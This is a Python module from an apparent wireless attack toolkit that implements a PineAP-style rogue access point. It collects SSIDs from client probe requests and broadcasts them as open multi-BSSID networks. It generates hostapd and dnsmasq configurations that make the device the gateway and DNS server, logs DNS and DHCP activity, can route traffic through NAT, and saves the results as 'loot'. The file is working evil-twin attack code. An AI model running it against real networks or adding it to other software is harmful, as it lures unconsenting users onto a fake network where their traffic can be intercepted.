"""PineAP-style SSID pool and multi-BSSID responder.

Cinder cannot honestly claim Karma probe-response on every adapter, so this
implements the practical equivalent: a persisted pool of SSIDs collected from
Recon probes (or added by hand) is advertised as an open multi-BSSID AP.  A
client that probes for one of those names can see and join it.

Optional NAT sharing and hostapd MAC/client filters are shared with the other
AP tools through :mod:`cinder.hardware.apnet`.
"""

from __future__ import annotations

import datetime as dt
import json
import re
import subprocess
import threading
import time
from dataclasses import asdict, dataclass, field
from pathlib import Path

from . import apnet, radio
from .capability import run as run_cmd, tool

DEFAULT_GATEWAY = "10.0.0.1"
MAX_POOL = 64
MAX_BSS = 8


def pool_path(paths) -> Path:
    return Path(paths.data) / "pineap" / "ssid_pool.json"


def loot_root(paths) -> Path:
    return Path(paths.data) / "loot" / "attacklab" / "pineap"


def _clean_ssid(value: str) -> str:
    text = " ".join(str(value or "").replace("#", "").split())
    return text[:32]


def load_pool(paths) -> list[str]:
    try:
        raw = json.loads(pool_path(paths).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return []
    if not isinstance(raw, list):
        return []
    out = []
    for value in raw:
        ssid = _clean_ssid(value)
        if ssid and ssid not in out:
            out.append(ssid)
    return out[:MAX_POOL]


def save_pool(paths, ssids: list[str]) -> Path:
    target = pool_path(paths)
    target.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
    clean = []
    for value in ssids:
        ssid = _clean_ssid(value)
        if ssid and ssid not in clean:
            clean.append(ssid)
    target.write_text(json.dumps(clean[:MAX_POOL], indent=2) + "\n", encoding="utf-8")
    try:
        target.chmod(0o600)
    except OSError:
        pass
    return target


def merge_probes(paths, snapshot: dict | None) -> int:
    """Add probed SSIDs from a Recon snapshot to the pool."""
    pool = load_pool(paths)
    added = 0
    for row in (snapshot or {}).get("ssids", []):
        ssid = _clean_ssid(getattr(row, "ssid", ""))
        if ssid and ssid not in pool and len(pool) < MAX_POOL:
            pool.append(ssid)
            added += 1
    if added:
        save_pool(paths, pool)
    return added


def available(sim: bool = False) -> tuple[bool, str]:
    if sim:
        return True, "simulator"
    missing = [name for name in ("hostapd", "dnsmasq") if tool(name) is None]
    if missing:
        return False, "missing " + ", ".join(missing)
    if not radio.ap_iface() and not [row for row in radio.interface_rows() if row.get("ap")]:
        return False, "no AP-capable interface"
    return True, "hostapd + dnsmasq ready"


@dataclass
class PineAPOptions:
    iface: str = ""
    gateway: str = DEFAULT_GATEWAY
    nat: bool = False
    upstream: str = ""
    allow_macs: list[str] = field(default_factory=list)
    deny_macs: list[str] = field(default_factory=list)
    max_clients: int = 0
    isolate: bool = False


def options_path(paths) -> Path:
    return Path(paths.data) / "pineap" / "options.json"


def load_options(paths) -> PineAPOptions:
    try:
        raw = json.loads(options_path(paths).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return PineAPOptions()
    if not isinstance(raw, dict):
        return PineAPOptions()
    known = {field.name for field in PineAPOptions.__dataclass_fields__.values()}
    values = {key: raw[key] for key in raw if key in known}
    options = PineAPOptions()
    for key, value in values.items():
        setattr(options, key, value)
    if isinstance(options.allow_macs, str):
        options.allow_macs = [v.strip() for v in options.allow_macs.split(",") if v.strip()]
    else:
        options.allow_macs = [str(v) for v in (options.allow_macs or [])]
    if isinstance(options.deny_macs, str):
        options.deny_macs = [v.strip() for v in options.deny_macs.split(",") if v.strip()]
    else:
        options.deny_macs = [str(v) for v in (options.deny_macs or [])]
    try:
        options.max_clients = max(0, min(128, int(options.max_clients or 0)))
    except (TypeError, ValueError):
        options.max_clients = 0
    options.isolate = bool(options.isolate)
    options.nat = bool(options.nat)
    options.iface = str(options.iface or "")
    options.gateway = str(options.gateway or DEFAULT_GATEWAY)
    options.upstream = str(options.upstream or "")
    return options


def save_options(paths, options: PineAPOptions) -> Path:
    target = options_path(paths)
    target.parent.mkdir(parents=True, exist_ok=True, mode=0o700)
    target.write_text(json.dumps(asdict(options), indent=2, default=list) + "\n",
                      encoding="utf-8")
    try:
        target.chmod(0o600)
    except OSError:
        pass
    return target


def _iface_mac(iface: str) -> str:
    rc, out, _ = run_cmd(["iw", "dev", iface, "info"], timeout=3)
    if rc == 0:
        match = re.search(r"addr\s+([0-9a-fA-F:]{17})", out)
        if match:
            return match.group(1).lower()
    return "02:00:00:00:00:01"


def _bssids(base: str, count: int) -> list[str]:
    parts = [int(part, 16) for part in base.split(":")]
    out = []
    for index in range(count):
        current = list(parts)
        current[-1] = (parts[-1] + index * 2) & 0xFF
        out.append(":".join(f"{part:02x}" for part in current))
    return out


def build_hostapd(iface: str, ssids: list[str], channel: int, run_dir: Path,
                  options: PineAPOptions | None = None) -> str:
    options = options or PineAPOptions()
    ssids = [_clean_ssid(value) for value in ssids if _clean_ssid(value)][:MAX_BSS]
    if not ssids:
        ssids = ["Free Wifi"]
    base = _iface_mac(iface)
    bssids = _bssids(base, len(ssids))
    lines = [
        f"interface={iface}",
        "driver=nl80211",
        f"ssid={ssids[0]}",
        "hw_mode=g",
        f"channel={max(1, min(14, int(channel)))}",
        "auth_algs=1",
        "wmm_enabled=1",
        "ignore_broadcast_ssid=0",
    ]
    apnet.apply_hostapd_filters(
        lines, run_dir, options.allow_macs, options.deny_macs,
        options.max_clients, options.isolate,
    )
    for index, ssid in enumerate(ssids[1:], start=1):
        lines += [
            f"bss={iface}_{index}",
            f"ssid={ssid}",
            f"bssid={bssids[index]}",
            "auth_algs=1",
            "wmm_enabled=1",
            "ignore_broadcast_ssid=0",
        ]
    return "\n".join(lines) + "\n"


def build_dnsmasq(iface: str, gateway: str, nat: bool) -> str:
    prefix = ".".join(gateway.split(".")[:3])
    lines = [
        f"interface={iface}",
        "bind-interfaces",
        f"dhcp-range={prefix}.10,{prefix}.100,12h",
        f"dhcp-option=3,{gateway}",
        f"dhcp-option=6,{gateway}",
        "dhcp-authoritative",
        "log-queries",
        "log-dhcp",
    ]
    lines += apnet.dnsmasq_upstream_conf(nat, gateway)
    return "\n".join(lines) + "\n"


def _pump(pipe, job) -> None:
    try:
        for line in pipe:
            text = line.rstrip()
            if text:
                job.log(text)
    except (OSError, ValueError):
        pass


def _start(argv: list[str], job):
    job.log("$ " + " ".join(argv))
    try:
        proc = subprocess.Popen(
            argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
            stdin=subprocess.DEVNULL, text=True, bufsize=1, errors="replace",
            start_new_session=True,
        )
    except OSError as exc:
        job.log(f"!{argv[0]}: {exc}")
        return None
    if proc.stdout is not None:
        threading.Thread(target=_pump, args=(proc.stdout, job), daemon=True).start()
    return proc


def _stop(proc, name: str, job) -> None:
    if proc is None:
        return
    if proc.poll() is None:
        try:
            proc.terminate()
            proc.wait(timeout=4)
        except (OSError, subprocess.TimeoutExpired):
            try:
                proc.kill()
                proc.wait(timeout=2)
            except (OSError, subprocess.TimeoutExpired):
                pass
    try:
        if proc.stdout is not None:
            proc.stdout.close()
    except OSError:
        pass
    job.log(f"+ stopped {name}")


def _restore_iface(iface: str, job) -> None:
    run_cmd(["ip", "link", "set", iface, "down"], timeout=6)
    run_cmd(["iw", "dev", iface, "set", "type", "managed"], timeout=8)
    run_cmd(["ip", "link", "set", iface, "up"], timeout=6)
    if tool("nmcli") is not None:
        run_cmd(["nmcli", "device", "set", iface, "managed", "yes"], timeout=8)
    job.log(f"+ restored {iface} to managed mode")


def _pick_iface(options: PineAPOptions) -> str:
    if options.iface and radio.ap_capable(options.iface):
        return options.iface
    spare = radio.ap_iface()
    if spare:
        return spare
    rows = [row for row in radio.interface_rows() if row.get("ap")]
    return rows[0]["name"] if rows else ""


def run(paths, ssids: list[str], channel: int, duration: int,
        options: PineAPOptions, job) -> bool:
    ssids = [_clean_ssid(value) for value in ssids if _clean_ssid(value)][:MAX_BSS]
    if not ssids:
        job.log("!the SSID pool is empty")
        return False
    if not available()[0] and not tool("hostapd"):
        job.log("!hostapd/dnsmasq are required")
        return False
    iface = _pick_iface(options)
    if not iface:
        job.log("!no AP-capable interface")
        return False
    held = radio.acquire("pineap")
    if not held.ok:
        job.log(f"!radio busy with {held.holder}")
        return False
    hostapd_proc = None
    dnsmasq_proc = None
    nat_state = apnet.NatState()
    root = loot_root(paths) / dt.datetime.now().strftime("pineap-%Y%m%d-%H%M%S")
    hostapd_conf = root / "hostapd.conf"
    dnsmasq_conf = root / "dnsmasq.conf"
    try:
        root.mkdir(parents=True, exist_ok=True, mode=0o700)
        hostapd_conf.write_text(
            build_hostapd(iface, ssids, channel, root, options),
            encoding="utf-8")
        dnsmasq_conf.write_text(
            build_dnsmasq(iface, options.gateway, options.nat),
            encoding="utf-8")
    except (OSError, ValueError) as exc:
        job.log(f"!could not configure PineAP: {exc}")
        radio.release("pineap")
        return False
    try:
        if tool("nmcli") is not None:
            run_cmd(["nmcli", "device", "set", iface, "managed", "no"], timeout=8)
        run_cmd(["ip", "link", "set", iface, "down"], timeout=6)
        run_cmd(["iw", "dev", iface, "set", "type", "managed"], timeout=8)
        run_cmd(["ip", "link", "set", iface, "up"], timeout=6)
        run_cmd(["ip", "addr", "replace", f"{options.gateway}/24", "dev", iface], timeout=8)
        hostapd_proc = _start(["hostapd", str(hostapd_conf)], job)
        dnsmasq_proc = _start(["dnsmasq", "--conf-file=" + str(dnsmasq_conf),
                               "--no-daemon"], job)
        if hostapd_proc is None or dnsmasq_proc is None:
            job.log("!could not start the AP services")
            return False
        time.sleep(1.2)
        for name, proc in (("hostapd", hostapd_proc), ("dnsmasq", dnsmasq_proc)):
            if proc.poll() is not None:
                job.log(f"!{name} exited {proc.returncode}")
                return False
        if options.nat:
            upstream = options.upstream or radio.default_iface()
            if upstream and upstream != iface:
                nat_state = apnet.enable_nat(upstream, iface, job)
            else:
                job.log("!NAT skipped: no upstream interface")
        job.log(f"# PineAP responder: {len(ssids)} SSID(s) on {iface} ch{channel}")
        job.log(f"# gateway {options.gateway}  NAT {nat_state.enabled}")
        started = time.monotonic()
        limit = max(15, min(3600, int(duration)))
        while time.monotonic() - started < limit:
            if job.cancel_event.is_set():
                break
            remaining = max(0.0, limit - (time.monotonic() - started))
            job.progress(min(1.0, 1 - remaining / limit), f"{int(remaining)}s left")
            time.sleep(0.3)
        return True
    finally:
        apnet.disable_nat(nat_state, job)
        _stop(dnsmasq_proc, "dnsmasq", job)
        _stop(hostapd_proc, "hostapd", job)
        run_cmd(["ip", "addr", "del", f"{options.gateway}/24", "dev", iface], timeout=6)
        _restore_iface(iface, job)
        radio.release("pineap")
        job.log(f"+ PineAP loot {root}")


def lines(paths) -> list[str]:
    pool = load_pool(paths)
    ok, note = available()
    out = ["# PineAP SSID pool", f"status   {ok}  {note}",
           f"pool     {len(pool)} SSID(s)", f"loot     {loot_root(paths)}", ""]
    out += [f"  {ssid}" for ssid in pool[:40]]
    if not pool:
        out.append("  empty; import probes from Recon or add one")
    out += ["", "The responder advertises the pool as an open",
            "multi-BSSID AP. Clients that probe a matching SSID",
            "can join it. NAT and MAC/client filters are optional."]
    return out
